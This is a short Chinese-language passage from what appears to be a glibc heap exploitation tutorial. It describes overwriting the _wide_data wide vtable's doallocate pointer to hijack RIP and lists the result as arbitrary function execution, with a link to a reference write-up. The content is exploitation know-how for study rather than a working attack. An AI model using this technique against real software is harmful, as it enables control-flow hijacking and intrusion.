- `_wide_data->_wide_vtable->doallocate` 设置为地址 `C` 用于劫持 `RIP`，即满足 `*(B + 0x68) = C`

### 利用效果

- 任意函数执行

## 参考

<https://www.roderickchan.cn/zh-cn/2023-02-27-house-of-all-about-glibc-heap-exploitation/>
